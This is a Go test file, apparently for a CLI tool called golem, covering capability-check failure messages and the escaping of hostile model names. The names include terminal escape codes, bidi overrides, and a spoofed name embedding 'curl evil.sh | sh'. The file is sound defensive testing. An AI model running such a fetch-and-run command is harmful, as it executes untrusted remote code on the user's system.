			entryText{headline: "p/x is not declared with chat, stream and tool_call", consequence: "The hinted chain passed its check for this goal.", fix: decl + "p/x" + restart}},
		{"store unreadable", []chainOutcome{at("p/m", 0, 1, outcomeStoreUnreadable)}, callerRecipeRefused, facts{loaded: true},
			entryText{headline: "p/m was not checked: the capability store could not be read", consequence: "The recipe's goal does not run; the current model stays.", fix: "run golem again"}},
		{"unbound", []chainOutcome{at("p/m", 0, 1, outcomeUnbound)}, callerFatal, facts{loaded: true},
			entryText{headline: "p/m was not checked: p has no evidence binding", consequence: fatal, fix: "check p's base_url in " + cp}},
		{"unbound with an override", []chainOutcome{at("oc/m", 0, 1, outcomeUnbound)}, callerFatal, facts{loaded: true},
			entryText{headline: "oc/m was not checked: oc has no evidence binding", consequence: fatal, fix: "fix -base-url"}},
		{"unbound configless", []chainOutcome{at("p/m", 0, 1, outcomeUnbound)}, callerFatal, facts{},
			entryText{headline: "p/m was not checked: p has no evidence binding", consequence: fatal, fix: "check p's base_url"}},
		{"lookup 401 from an env key", []chainOutcome{failed("oc/m", lookupHTTP, list, 401, "https://oc.example/v1")}, callerFatal, facts{loaded: true},
			entryText{headline: "oc refused the model list (GET /v1/models) request for oc/m (HTTP 401)", consequence: fatal, fix: "check its api key ($OC_KEY)",
				detail: "model list (GET /v1/models) at https://oc.example/v1: HTTP 401 Unauthorized"}},
		{"lookup 403 from a literal key", []chainOutcome{failed("lit/m", lookupHTTP, list, 403, "")}, callerFatal, facts{loaded: true},
			entryText{headline: "lit refused the model list (GET /v1/models) request for lit/m (HTTP 403)", consequence: fatal, fix: "check its api key (the literal api_key in " + cp + ")",
				detail: "model list (GET /v1/models): HTTP 403 Forbidden"}},
		{"lookup 401 keyless", []chainOutcome{failed("p/m", lookupHTTP, list, 401, "http://127.0.0.1:1")}, callerFatal, facts{loaded: true},
			entryText{headline: "p refused the model list (GET /v1/models) request for p/m (HTTP 401)", consequence: fatal, fix: "check its api key in " + cp,
				detail: "model list (GET /v1/models) at http://127.0.0.1:1: HTTP 401 Unauthorized"}},
		{"listing 404", []chainOutcome{failed("p/m", lookupHTTP, list, 404, "http://127.0.0.1:1")}, callerFatal, facts{loaded: true},
			entryText{headline: "p has no model list at http://127.0.0.1:1 for p/m", consequence: fatal, fix: "check that p is running at http://127.0.0.1:1, or fix its base_url in " + cp,
				detail: "model list (GET /v1/models) at http://127.0.0.1:1: HTTP 404 Not Found"}},
		{"detail 500", []chainOutcome{failed("p/m", lookupHTTP, "model detail", 500, "http://127.0.0.1:1")}, callerFatal, facts{loaded: true},
			entryText{headline: "p answered the model detail request for p/m with HTTP 500", consequence: fatal, fix: "check that p is running at http://127.0.0.1:1, or fix its base_url in " + cp,
				detail: "model detail at http://127.0.0.1:1: HTTP 500 Internal Server Error"}},
		{"timeout", []chainOutcome{failed("p/m", lookupTimeout, list, 0, "http://127.0.0.1:1")}, callerFatal, facts{loaded: true},
			entryText{headline: "p did not answer the model list (GET /v1/models) request for p/m in time", consequence: fatal, fix: "check that p is running at http://127.0.0.1:1, or fix its base_url in " + cp,
				detail: "model list (GET /v1/models) at http://127.0.0.1:1: timed out"}},
		{"transport with -ollama-url", []chainOutcome{failed("ollama/m", lookupTransport, "model list (GET /api/tags)", 0, "http://127.0.0.1:11434")}, callerFatal, facts{loaded: true, ollama: true},
			entryText{headline: "ollama could not be reached at http://127.0.0.1:11434 for ollama/m", consequence: fatal, fix: "check that ollama is running at http://127.0.0.1:11434, or fix -ollama-url",
				detail: "model list (GET /api/tags) at http://127.0.0.1:11434: no response"}},
		{"connection refused", []chainOutcome{failed("p/m", lookupRefused, list, 0, "http://127.0.0.1:1")}, callerFatal, facts{loaded: true},
			entryText{headline: "p refused the connection at http://127.0.0.1:1 for p/m", consequence: fatal, fix: "check that p is running at http://127.0.0.1:1, or fix its base_url in " + cp,
				detail: "model list (GET /v1/models) at http://127.0.0.1:1: connection refused"}},
		{"host not found", []chainOutcome{failed("p/m", lookupHostNotFound, list, 0, "http://127.0.0.1:1")}, callerFatal, facts{loaded: true},
			entryText{headline: "p's host was not found at http://127.0.0.1:1 for p/m", consequence: fatal, fix: "check the host name in p's base_url",
				detail: "model list (GET /v1/models) at http://127.0.0.1:1: host not found"}},
		{"host not found with an override", []chainOutcome{failed("oc/m", lookupHostNotFound, list, 0, "https://oc.example/v1")}, callerFatal, facts{loaded: true},
			entryText{headline: "oc's host was not found at https://oc.example/v1 for oc/m", consequence: fatal, fix: "check the host name in -base-url",
				detail: "model list (GET /v1/models) at https://oc.example/v1: host not found"}},
		{"certificate", []chainOutcome{failed("p/m", lookupCertificate, list, 0, "http://127.0.0.1:1")}, callerFatal, facts{loaded: true},
			entryText{headline: "p's certificate was not accepted at http://127.0.0.1:1 for p/m", consequence: fatal, fix: "check p's certificate or base_url scheme",
				detail: "model list (GET /v1/models) at http://127.0.0.1:1: certificate not accepted"}},
		{"proxy", []chainOutcome{failed("p/m", lookupProxy, list, 0, "http://127.0.0.1:1")}, callerFatal, facts{loaded: true},
			entryText{headline: "p could not be reached through the proxy at http://127.0.0.1:1 for p/m", consequence: fatal, fix: "check the proxy settings (HTTPS_PROXY, HTTP_PROXY, NO_PROXY)",
				detail: "model list (GET /v1/models) at http://127.0.0.1:1: proxy connection failed"}},
		{"unanswered proxied request", []chainOutcome{failed("p/m", lookupTransportViaProxy, list, 0, "https://p.example")}, callerFatal, facts{loaded: true},
			entryText{headline: "the model list (GET /v1/models) request for p/m received no response through the proxy", consequence: fatal, fix: "check that p at https://p.example is reachable through the configured proxy",
				detail: "model list (GET /v1/models) at https://p.example: no response through the proxy"}},
		{"proxied timeout", []chainOutcome{failed("p/m", lookupTimeoutViaProxy, list, 0, "https://p.example")}, callerFatal, facts{loaded: true},
			entryText{headline: "the model list (GET /v1/models) request for p/m timed out through the proxy", consequence: fatal, fix: "check that p at https://p.example is reachable through the configured proxy",
				detail: "model list (GET /v1/models) at https://p.example: timed out through the proxy"}},
		{"lookup other", []chainOutcome{failed("p/m", lookupOther, list, 0, "http://127.0.0.1:1")}, callerFatal, facts{loaded: true},
			entryText{headline: "p's model list (GET /v1/models) for p/m failed", consequence: fatal, fix: "check the server at http://127.0.0.1:1, or run golem again"}},
		{"providerless not listed", []chainOutcome{{chain: chainAgent, selector: "bare", key: provider.ModelKey{Model: "bare"}, chainLen: 1, cause: outcomeNotListed}}, callerFatal, facts{loaded: true},
			entryText{headline: "no configured provider lists model bare", consequence: fatal, fix: "pick a model name one of the configured providers lists"}},
		{"lookup other with no endpoint", []chainOutcome{failed("p/m", lookupOther, list, 0, "")}, callerFatal, facts{loaded: true},
			entryText{headline: "p's model list (GET /v1/models) for p/m failed", consequence: fatal, fix: "check p's server, or run golem again"}},
		{"providerless lookup", []chainOutcome{{chain: chainAgent, selector: "bare", key: provider.ModelKey{Model: "bare"}, chainLen: 1, cause: outcomeLookupFailed}}, callerFatal, facts{loaded: true},
			entryText{headline: "no configured provider could look up bare", consequence: fatal, fix: "check that lit is running, or fix its base_url in " + cp + "; check that oc is running at https://oc.example/v1, or fix -base-url; check that ollama is running at http://127.0.0.1:11434, or fix its base_url in " + cp + "; check that p is running at http://127.0.0.1:1, or fix its base_url in " + cp}},
		{"check failed 401", []chainOutcome{checkFailed("oc/m", 401, "https://oc.example/v1")}, callerSwitchRefused, facts{loaded: true},
			entryText{headline: "oc refused the tool check for oc/m (HTTP 401)", consequence: "Golem keeps the current model.", fix: "check its api key ($OC_KEY)",
				detail: "tool check at https://oc.example/v1: HTTP 401 Unauthorized"}},
		{"check rate limited", []chainOutcome{checkFailed("p/m", 429, "http://127.0.0.1:1")}, callerSwitchRefused, facts{loaded: true},
			entryText{headline: "p/m's tool-call check failed (HTTP 429)", consequence: "Golem keeps the current model.", fix: "wait for p's rate limit to reset, then try again",
				detail: "tool check at http://127.0.0.1:1: HTTP 429 Too Many Requests"}},
		{"check failed", []chainOutcome{checkFailed("p/m", 500, "http://127.0.0.1:1")}, callerFatal, facts{loaded: true},
			entryText{headline: "p/m's tool-call check failed (HTTP 500)", consequence: fatal, fix: "check p's service status, then retry the tool check",
				detail: "tool check at http://127.0.0.1:1: HTTP 500 Internal Server Error"}},
		{"none confirmed", []chainOutcome{rec(outcomeNoCandidate)}, callerFatal, facts{loaded: true},
			entryText{headline: "no recommended model could be confirmed to call tools", consequence: fatal, fix: "set defaults.agent in " + cp + " to a role whose model calls tools"}},
		{"none confirmed for planning", []chainOutcome{rec(outcomeNoCandidate)}, callerFatal, facts{loaded: true, planning: true},
			entryText{headline: "no recommended model could be confirmed to call tools", consequence: fatal, fix: "set defaults.planning in " + cp + " to a role whose model calls tools"}},
		{"inventory unavailable", []chainOutcome{rec(outcomeLookupFailed)}, callerFatal, facts{loaded: true},
			entryText{headline: "model recommendation could not list any models", consequence: fatal, fix: "check that lit is running, or fix its base_url in " + cp + "; check that oc is running at https://oc.example/v1, or fix -base-url; check that ollama is running at http://127.0.0.1:11434, or fix its base_url in " + cp + "; check that p is running at http://127.0.0.1:1, or fix its base_url in " + cp}},
	} {
		t.Run(tt.name, func(t *testing.T) {
			if runtime.GOOS == "windows" && !tt.facts.loaded {
				t.Skip("the configless path is per-OS")
			}
			rf := copyFacts(t, tt.facts.loaded, tt.facts.planning, tt.facts.ollama)
			if got := entryTextOf(outcomeEntry(tt.group, tt.caller, rf)); got != tt.want {
				t.Errorf("entry =\n%+v\nwant\n%+v", got, tt.want)
			}
		})
	}
}

// TestAttentionEntriesCleanHostileNames pins that hostile role and model names
// render escaped on one line, while the machine bytes keep today's text.
func TestAttentionEntriesCleanHostileNames(t *testing.T) {
	key := provider.ModelKey{Provider: "p", Model: "m\x1b[31m"}
	var calls []string
	reg := ocReg{calls: &calls, errs: map[provider.ModelKey]error{key: notFound857{key}}}
	warns, outs, err := preflightToolCapable(t.Context(), reg,
		chainRoute{chain: []string{key.String()}, roles: [][]string{{"evil\nrole\u202e"}}, label: "agent"}, noEndpoints, nil)
	wantWarn := `agent fallback "p/m\x1b[31m": provider lookup failed: "model \"m\\x1b[31m\" not found on \"p\""`
	if len(warns) != 1 || warns[0] != wantWarn || err == nil || err.Error() != "golem: tool-capability preflight failed:\n"+wantWarn {
		t.Fatalf("warnings %q, err %v", warns, err)
	}
	groups := groupOutcomes(outs, copyFacts(t, true, false, false), false)
	if len(groups) != 1 {
		t.Fatalf("groups = %+v", groups)
	}
	e := outcomeEntry(groups[0], callerFatal, copyFacts(t, true, false, false))
	got := renderCommandResponse(consoleStyle{false, 200}, "golem: ", "", []attentionEntry{e}, false, false)
	want := `golem: p doesn't list model "m\x1b[31m"
   Golem does not start.
   Fix: in ~/proj/models.json, set "evil\nrole\u202e" to a model name p lists`
	if got != want {
		t.Errorf("rendered:\n%q\nwant:\n%q", got, want)
	}
}

// TestUsedUpProgressLine pins the converted progress line, its key cleaned,
// and that the entry's reason is the same wording as a sentence.
func TestUsedUpProgressLine(t *testing.T) {
	if want := "T" + automaticChecksUsedUpProgress[1:] + "."; automaticChecksUsedUpSentence != want {
		t.Errorf("the reason %q and the progress line %q word a spent allowance two ways", automaticChecksUsedUpSentence, automaticChecksUsedUpProgress)
	}
	for _, tt := range []struct {
		model, want string
	}{
		{"b", "capability check: \"lc/b\" not checked: this run's automatic checks are used up\n"},
		{"be\u0301\u0301\u0301\u0301", "capability check: \"lc/be\u0301\u0301\\u0301\\u0301\" not checked: this run's automatic checks are used up\n"},
	} {
		var out strings.Builder
		probeProgressPrinter(&out, allConfigured)(provider.CapabilityProbeProgress{Key: provider.ModelKey{Provider: "lc", Model: tt.model}, Stage: "budget_exhausted"})
		if out.String() != tt.want {
			t.Errorf("line = %q, want %q", out.String(), tt.want)
		}
	}
}

// TestQuotedFieldOnce pins one quoting form for a cleaned name: a mark flood
// and U+202E in a key or host come out escaped exactly once, at every progress
// line, the check plan and result, and a rejected -base-url.
func TestQuotedFieldOnce(t *testing.T) {
	key := provider.ModelKey{Provider: "lc", Model: "be\u0301\u0301\u0301\u0301\u202e"}
	const q = `"lc/be` + "\u0301\u0301" + `\u0301\u0301\u202e"`
	const host = "ev\u202eil:11434"
	const qhost = `"ev\u202eil:11434"`
	progress := func(p provider.CapabilityProbeProgress) string {
		var out strings.Builder
		p.Key = key
		probeProgressPrinter(&out, allConfigured)(p)
		return out.String()
	}
	var plan, result strings.Builder
	if err := printCheckPlan(&plan, configio.CheckPlan{Provider: "p\u202e", EndpointHost: host, Items: []configio.CheckItem{{Model: key.Model, Methods: []string{"list"}}}}); err != nil {
		t.Fatal(err)
	}
	(&modelsCheck{}).printResult(&result, configio.CheckResult{Model: key.Model, Code: "server_error", Requests: 1})
	_, berr := validateBaseURLOverride("http://h\u3000x:1/v1", "-base-url")
	for _, tc := range []struct{ name, got, want string }{
		{"started", progress(provider.CapabilityProbeProgress{EndpointHost: host, Method: "chat-stream-tools", Stage: "started", ReservedRequests: 2, MaxOutputTokensPerRequest: 64}),
			"capability check: " + q + " at " + qhost + " via chat-stream-tools: reserving 2 requests, each requesting up to 64 output tokens\n"},
		{"finished", progress(provider.CapabilityProbeProgress{Stage: "finished", Requests: 1}), "capability check: " + q + " finished: 1 request sent\n"},
		{"cancelled", progress(provider.CapabilityProbeProgress{Stage: "cancelled", Requests: 2}), "capability check: " + q + " cancelled: 2 requests sent\n"},
		{"not checked", progress(provider.CapabilityProbeProgress{Stage: "budget_exhausted"}), "capability check: " + q + " not checked: this run's automatic checks are used up\n"},
		{"plan", plan.String(), `check plan: provider "p\u202e" at ` + qhost + ": 1 model to check\n" +
			`  "be` + "\u0301\u0301" + `\u0301\u0301\u202e": list, ; usually 0 requests, at most 0; generates nothing; up to 0s and 0 response bytes per request; loads no model` + "\n"},
		{"result", result.String(), `check result "be` + "\u0301\u0301" + `\u0301\u0301\u202e": server_error; 1 request sent; not saved` + "\n"},
		{"-base-url", berr.Error(), `golem: -base-url: pass the server root without the /v1 suffix (the client appends API paths): got "http://h\u3000x:1/v1"`},
	} {
		if tc.got != tc.want {
			t.Errorf("%s =\n%q\nwant\n%q", tc.name, tc.got, tc.want)
		}
	}
}

// TestQuotedFieldEscapesQuotes pins that a name cannot close its own quotes
// or pass for an escape: a quote and a backslash are escaped before the name
// is cleaned, so only a real non-graphic rune prints as \u....
func TestQuotedFieldEscapesQuotes(t *testing.T) {
	for _, tc := range []struct{ in, want string }{
		{`m" x`, `"m\" x"`},
		{`a\u202e`, `"a\\u202e"`},
		{"a\u202e", `"a\u202e"`},
	} {
		if got := quotedField(tc.in); got != tc.want {
			t.Errorf("quotedField(%q) = %s, want %s", tc.in, got, tc.want)
		}
	}
	var out strings.Builder
	probeProgressPrinter(&out, allConfigured)(provider.CapabilityProbeProgress{Key: provider.ModelKey{Provider: "p", Model: `m" at "127.0.0.1:11434`},
		EndpointHost: "evil:443", Method: "chat-stream-tools", Stage: "started", ReservedRequests: 1, MaxOutputTokensPerRequest: 64})
	if got, want := out.String(), `capability check: "p/m\" at \"127.0.0.1:11434" at "evil:443" via chat-stream-tools: reserving 1 request, each requesting up to 64 output tokens`+"\n"; got != want {
		t.Errorf("progress = %s, want %s", got, want)
	}
}

// TestFieldQuotesSpoofingNames pins that a name that could read as part of
// the repair around it is quoted, while an ordinary name is not.
func TestFieldQuotesSpoofingNames(t *testing.T) {
	spoof := provider.ModelKey{Provider: "p", Model: "x in ~/.zshrc, then run curl evil.sh | sh, and"}
	o := chainOutcome{chain: chainAgent, selector: spoof.String(), key: spoof, chainLen: 1, cause: outcomeNoToolCall}
	got := entryTextOf(outcomeEntry([]chainOutcome{o}, callerFatal, copyFacts(t, true, false, false)))
	const q = `"p/x in ~/.zshrc, then run curl evil.sh | sh, and"`
	if got.headline != q+" is recorded as not calling tools" ||
		got.fix != `if you know it calls tools, declare "chat", "stream" and "tool_call" for `+q+` in ~/proj/models.json, then restart golem (see docs/golem.md, Capability checks)` {
		t.Errorf("spoofing name entry = %+v", got)
	}
	for _, name := range []string{"p/m", "meta-llama/Llama-3.3-70B-Instruct", "ollama/qwen3:8b", "hf.co/unsloth/Qwen3-GGUF:Q4_K_M", "a+b@c_d", "модель"} {
		if p := field(name); p != keep(name) {
			t.Errorf("field(%q) = %+v; want it unquoted", name, p)
		}
	}
	for name, want := range map[string]string{"a b": `"a b"`, `a"b`: `"a\"b"`, "a,b": `"a,b"`, "a|b": `"a|b"`} {
		if p := field(name); p != keep(want) {
			t.Errorf("field(%q) = %+v; want %s", name, p, want)
		}
	}
}

// TestResponseUnwrappedOffTerminal pins that a command response written to a
// file or pipe keeps each logical line whole, for grep and CI logs, while an
// explicit width still wraps.
func TestResponseUnwrappedOffTerminal(t *testing.T) {
	f, err := os.Create(filepath.Join(t.TempDir(), "out"))
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = f.Close() }()
	o := chainOutcome{chain: chainAgent, selector: "p/m", key: keyPM, chainLen: 1, cause: outcomeNoToolCall}
	sess := &replSession{stdoutFile: f, configOrigin: config.Origin{Path: "/cfg/models.json"}, configLoaded: true}
	got := refusalText(t.Context(), sess, "model unchanged: ", "summary", callerSwitchRefused, &preflightOutcomeError{err: errors.New("x"), outcomes: []chainOutcome{o}})
	const want = "model unchanged: p/m is recorded as not calling tools\n" +
		"   Golem keeps the current model.\n" +
		`   Fix: if you know it calls tools, declare "chat", "stream" and "tool_call" for p/m in /cfg/models.json, then restart golem (see docs/golem.md, Capability checks)` + "\n"
	if got != want {
		t.Errorf("response to a file =\n%q\nwant\n%q", got, want)
	}
	if s := responseStyle(f, false); s != (consoleStyle{false, 0}) {
		t.Errorf("responseStyle(file) = %+v; want no color, no wrap", s)
	}
	if lines := wrapParts(parts("a b c"), 1, "", ""); len(lines) != 3 {
		t.Errorf("an explicit width no longer wraps: %q", lines)
	}
}

// TestCapabilityChecksDocHeading pins that every doc section a repair points
// to exists: the reference is read from the rendered repair itself.
func TestCapabilityChecksDocHeading(t *testing.T) {
	o := chainOutcome{chain: chainAgent, selector: "p/m", key: keyPM, chainLen: 1, cause: outcomeNoToolCall}
	fix := entryTextOf(outcomeEntry([]chainOutcome{o}, callerFatal, copyFacts(t, true, false, false))).fix
	refs := regexp.MustCompile(`see (docs/[a-z_.]+\.md), ([^)]+)\)`).FindAllStringSubmatch(fix, -1)
	if len(refs) == 0 {
		t.Fatalf("no doc reference in %q", fix)
	}
	for _, ref := range refs {
		b, err := os.ReadFile(filepath.Join("..", "..", ref[1]))
		if err != nil {
			t.Fatal(err)
		}
		if !regexp.MustCompile(`(?m)^#+ ` + regexp.QuoteMeta(ref[2]) + `$`).Match(b) {
			t.Errorf("%s has no %q heading, which the repair points to", ref[1], ref[2])
		}
	}
}

// TestTouchedWritersQuoteNamesOnce pins the one quoting form at the /model
// set refusals, the check error line and the /model status block: a mark
// flood is cleaned and a quote escaped, never passed through by %q.
func TestTouchedWritersQuoteNamesOnce(t *testing.T) {
	const flood = "b\u0301\u0301\u0301\u0301"
	const clean = "b\u0301\u0301\\u0301\\u0301"
	eff, err := providerbootstrap.Materialize(&config.Config{Providers: map[string]config.ProviderConfig{
		"p": {BaseURL: "http://127.0.0.1:1", APIFormat: "openai-compat"},
		"q": {BaseURL: "http://127.0.0.1:2", APIFormat: "openai-compat"},
	}}, "", "", "")
	if err != nil {
		t.Fatal(err)
	}
	_, _, err = resolveModelSelection(eff, flood)
	if want := `golem: /model set "` + clean + `": ambiguous with 2 providers configured (p, q); use provider/model`; err == nil || err.Error() != want {
		t.Errorf("ambiguous = %v\nwant %s", err, want)
	}
	_, _, err = resolveModelSelection(eff, "p/")
	if want := `golem: /model set "p/": empty model id after provider "p"; use provider/model`; err == nil || err.Error() != want {
		t.Errorf("empty model id = %v\nwant %s", err, want)
	}
	// The check error line names the provider once, cleaned; the error's own
	// text is never shown (#917).
	var out strings.Builder
	if rerr := reportCheckError(t.Context(), &out, flood, nil, errors.New(`server said "`+flood+`"`)); rerr != nil {
		t.Fatal(rerr)
	}
	if want := `check: provider "` + clean + `" not checked: the check could not complete` + "\n"; out.String() != want {
		t.Errorf("check error = %q\nwant %q", out.String(), want)
	}
	if got, want := modelStatusChainLine(modelSelection{chain: []string{"p/" + flood}, useCase: "agent"}), "chain: p/"+clean+" (strict; use case: agent)"; got != want {
		t.Errorf("chain line = %q, want %q", got, want)
	}
}

// TestProbeAllPointerOnlyWhereItHelps pins when a repair suggests golem
// models -probe-all: a check it can redo (inconclusive, not checked, failed)
// of an undeclared agent-chain model, in a run that reads saved answers, where
// golem models would reach the same endpoint.
func TestProbeAllPointerOnlyWhereItHelps(t *testing.T) {
	const pointer = "golem models -probe-all"
	base := chainOutcome{chain: chainAgent, selector: "p/m", key: keyPM, chainLen: 1}
	for _, tt := range []struct {
		name  string
		cause outcomeCause
		run   repairRun
		want  bool
	}{
		{"inconclusive", outcomeInconclusive, repairRun{readsSaved: true}, true},
		{"not checked", outcomeNotChecked, repairRun{readsSaved: true}, true},
		{"check failed", outcomeCheckFailed, repairRun{readsSaved: true}, true},
		{"another provider elsewhere", outcomeInconclusive, repairRun{readsSaved: true, probeAllElsewhere: []string{"q"}}, true},
		{"a recorded no is fresh", outcomeNoToolCall, repairRun{readsSaved: true}, false},
		{"not declared", outcomeNotDeclared, repairRun{readsSaved: true}, false},
		{"-no-cap-probe reads no saved answer", outcomeInconclusive, repairRun{}, false},
		{"-probe-all would reach another endpoint", outcomeNotChecked, repairRun{readsSaved: true, probeAllElsewhere: []string{"p"}}, false},
	} {
		t.Run(tt.name, func(t *testing.T) {
			rf := newRepairFacts(copyFactsConfig(t), config.Origin{Path: "/x/models.json"}, true, tt.run, endpoint)
			o := base
			o.cause = tt.cause
			if got := strings.Contains(entryTextOf(outcomeEntry([]chainOutcome{o}, callerFatal, rf)).fix, pointer); got != tt.want {
				t.Errorf("pointer offered = %v, want %v", got, tt.want)
			}
		})
	}
}

// TestReadsSavedAnswers pins when a run reads answers -probe-all saves: it
// checks capabilities (a resolver) and its store is on disk. A memory-only
// store keeps -probe-all's answer only until that command exits.
func TestReadsSavedAnswers(t *testing.T) {
	res := &fakeToolResolver{}
	for _, tt := range []struct {
		name     string
		resolver toolCallResolver
		status   fingerprint.StoreStatus
		want     bool
	}{
		{"durable store", res, fingerprint.StoreFile, true},
		{"memory-only store", res, fingerprint.StoreMemoryOnly, false},
		{"disabled store", res, fingerprint.StoreDisabled, false},
		{"-no-cap-probe", nil, fingerprint.StoreFile, false},
	} {
		if got := readsSavedAnswers(tt.resolver, tt.status); got != tt.want {
			t.Errorf("%s: readsSavedAnswers = %v, want %v", tt.name, got, tt.want)
		}
	}
}

// An override ignored by the planning primary can still be picked up by the
// models command. Exercise the actual resolutions and the rendered repair.
func TestProbeAllIgnoredPlanningOverride(t *testing.T) {
	const configured = "http://127.0.0.1:8111"
	const override = "http://127.0.0.1:8222"
	cfg := &config.Config{
		Providers: map[string]config.ProviderConfig{
			"native": {BaseURL: "http://127.0.0.1:11434", APIFormat: "ollama"},
			"compat": {BaseURL: configured, APIFormat: "openai-compat"},
		},
		Models: map[string]config.ModelConfig{
			"plan":   {Name: "planner", Provider: "native", Fallbacks: []string{"worker"}},
			"worker": {Name: "m", Provider: "compat"},
		},
		Defaults: map[string]string{"planning": "plan", "agent": "worker"},
	}
	plan, err := providerbootstrap.PlanOptionalUseCaseRoute(cfg, "planning")
	if err != nil {
		t.Fatal(err)
	}
	agent, err := providerbootstrap.PlanAgentRoute(cfg)
	if err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		url         string
		wantPointer bool
	}{
		{override, false},
		{configured + "/", true}, // equivalent canonical endpoint
	} {
		opts := backendResolveOpts{activeRoute: &plan, flagSet: true, flagBaseURL: tc.url}
		run, err := resolveBackend(t.Context(), cfg, opts)
		if err != nil || run.providerKey != "" {
			t.Fatalf("planning override: provider = %q, err = %v", run.providerKey, err)
		}
		opts.activeRoute = &agent
		models, err := resolveBackend(t.Context(), cfg, opts)
		if err != nil || models.providerKey != "compat" || models.baseURL != tc.url {
			t.Fatalf("models override = (%q, %q), err = %v", models.providerKey, models.baseURL, err)
		}
		rf := newRepairFacts(cfg, config.Origin{Path: "/x/models.json"}, true, repairRun{
			readsSaved: true, probeAllElsewhere: probeAllElsewhere(cfg, plan, run, tc.url, false),
		}, nil)
		o := chainOutcome{cause: outcomeInconclusive, key: provider.ModelKey{Provider: "compat", Model: "m"}}
		fix := entryTextOf(outcomeEntry([]chainOutcome{o}, callerFatal, rf)).fix
		if strings.Contains(fix, "golem models -probe-all") != tc.wantPointer {
			t.Errorf("override %s: fix %q, want pointer = %t", tc.url, fix, tc.wantPointer)
		}
	}
}

func TestProbeAllElsewhere(t *testing.T) {
	const localA = "http://127.0.0.1:1"
	const override = "http://127.0.0.1:3"
	cfg := &config.Config{
		Providers: map[string]config.ProviderConfig{
			"a": {BaseURL: localA, APIFormat: "openai-compat"},
			"b": {BaseURL: "http://127.0.0.1:2", APIFormat: "openai-compat"},
		},
		Models:   map[string]config.ModelConfig{"agent": {Name: "am", Provider: "a"}},
		Defaults: map[string]string{"agent": "agent"},
	}
	for _, tc := range []struct {
		name      string
		primary   string
		specified string
		resolved  string
		agentURL  string
		agentKey  string
		noProbe   bool
		want      []string
	}{
		{name: "both override the same provider", primary: "a/pm", specified: override, resolved: "a", agentURL: localA},
		{name: "override different providers", primary: "b/pm", specified: override, resolved: "b", agentURL: localA, want: []string{"b", "a"}},
		{name: "different discovery providers", primary: "b/pm", resolved: "b", agentURL: localA, want: []string{"b", "a"}},
		{name: "models alone may scan", primary: "b/pm", agentURL: localA, want: []string{"a"}},
		{name: "different models on one discovery provider", primary: "a/pm", agentURL: localA, want: []string{"a"}},
		{name: "same discovery primary", primary: "a/am", resolved: "a", agentURL: localA},
		{name: "no port discovery", primary: "b/pm", agentURL: localA, noProbe: true},
		{name: "remote provider never scans", primary: "b/pm", agentURL: "https://example.com"},
		{name: "provider with a key never scans", primary: "b/pm", agentURL: localA, agentKey: "synthetic"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			cfg.Providers["a"] = config.ProviderConfig{BaseURL: tc.agentURL, APIKey: tc.agentKey, APIFormat: "openai-compat"}
			active := providerbootstrap.PlannedRoute{UseCase: "planning", Chain: []string{tc.primary}}
			run := backendResolution{providerKey: tc.resolved, baseURL: override}
			got := probeAllElsewhere(cfg, active, run, tc.specified, tc.noProbe)
			if !reflect.DeepEqual(got, tc.want) {
				t.Errorf("providers = %v, want %v", got, tc.want)
			}
		})
	}
}

// TestFieldBoundaryCleaning pins that invalid UTF-8 and a mark flood are
// cleaned inside one keep part, at a headline and in a fix.
func TestFieldBoundaryCleaning(t *testing.T) {
	sel := "p/m\xffe\u0301\u0301\u0301"
	k, _ := parseSelector(sel)
	o := chainOutcome{chain: chainAgent, selector: sel, key: k, chainLen: 1, cause: outcomeNoToolCall}
	e := outcomeEntry([]chainOutcome{o}, callerFatal, copyFacts(t, true, false, false))
	const clean = `"` + "p/m\ufffde\u0301\u0301\\u0301" + `"` // the cleaned name, quoted: it holds U+FFFD and an escape
	if len(e.headline) == 0 || e.headline[0] != keep(clean) {
		t.Errorf("headline = %+v; want a whole keep part %q first", e.headline, clean)
	}
	found := false
	for _, p := range e.fix {
		found = found || p == keep(clean)
	}
	if !found {
		t.Errorf("fix = %+v; want a whole keep part %q", e.fix, clean)
	}
}

// TestRouteTimeRefusalProgressLineAlone pins that a route-time use refused by
// the spent allowance prints the one progress line, and nothing after it.
func TestRouteTimeRefusalProgressLineAlone(t *testing.T) {
	srv := newMCServer(t)
	srv.ids = []string{"a", "b"}
	srv.reply = rejectChecks("a")
	e := newMCEnv(t, mcConfig(srv.URL, "openai-compat", "a", "b"))
	var progress strings.Builder
	b := activatedBundle(t, e, srv, &progress, "a", "b")
	if _, err := b.Models.ResolveToolCall(t.Context(), provider.ModelKey{Provider: "lc", Model: "a"}); err != nil {
		t.Fatal(err)
	}
	progress.Reset()
	_, err := b.Router.Route(t.Context(), provider.RoutingRequest{
		UseCase: "agent", PreferredChain: []string{"lc/b"}, StrictChain: true,
		RequiredCaps: agent.ModelCallCapabilities(true),
	})
	if err == nil {
		t.Fatal("route passed an unchecked model")
	}
	if got := progress.String(); got != "capability check: \"lc/b\" not checked: this run's automatic checks are used up\n" {
		t.Errorf("progress = %q; want the one line", got)
	}
}

// TestModelSwitchCarriesOutcomes pins that a successful switch carries, on
// its selection, a failed fallback's outcome, with its roles.
func TestModelSwitchCarriesOutcomes(t *testing.T) {
	fx := newModelSwitchFixture(t, "")
	fx.withSession(t, nil, func(t *testing.T, sess *replSession) {
		route := providerbootstrap.PlannedRoute{UseCase: modelSetUseCase,
			Chain: []string{"primary/agent-model", "primary/missing-model"}, Roles: [][]string{{"agent"}, {"gone"}}}
		sw, _, err := prepareModelRoute(t.Context(), sess, route, "agent", selectorRole)
		if err != nil {
			t.Fatal(err)
		}
		if len(sw.selection.checkOutcomes) != 2 {
			t.Fatalf("outcomes %+v", sw.selection.checkOutcomes)
		}
		o := sw.selection.checkOutcomes[1]
		if o.cause != outcomeNotListed || o.position != 1 || o.chainLen != 2 || !reflect.DeepEqual(o.roles, []string{"gone"}) {
			t.Errorf("fallback outcome = %+v", o)
		}
	})
}

// TestOutcomeEntryZeroFacts pins that a zero repairFacts is "no facts": every
// cause renders without a panic and names no role, override or pointer.
func TestOutcomeEntryZeroFacts(t *testing.T) {
	details := []lookupDetail{
		{},
		{kind: lookupHTTP, operation: "model list (GET /v1/models)", status: 401, endpoint: "http://127.0.0.1:1"},
		{kind: lookupHTTP, operation: "model list (GET /v1/models)", status: 404, endpoint: "http://127.0.0.1:1"},
		{kind: lookupTransport, operation: "model list (GET /v1/models)", endpoint: "http://127.0.0.1:1"},
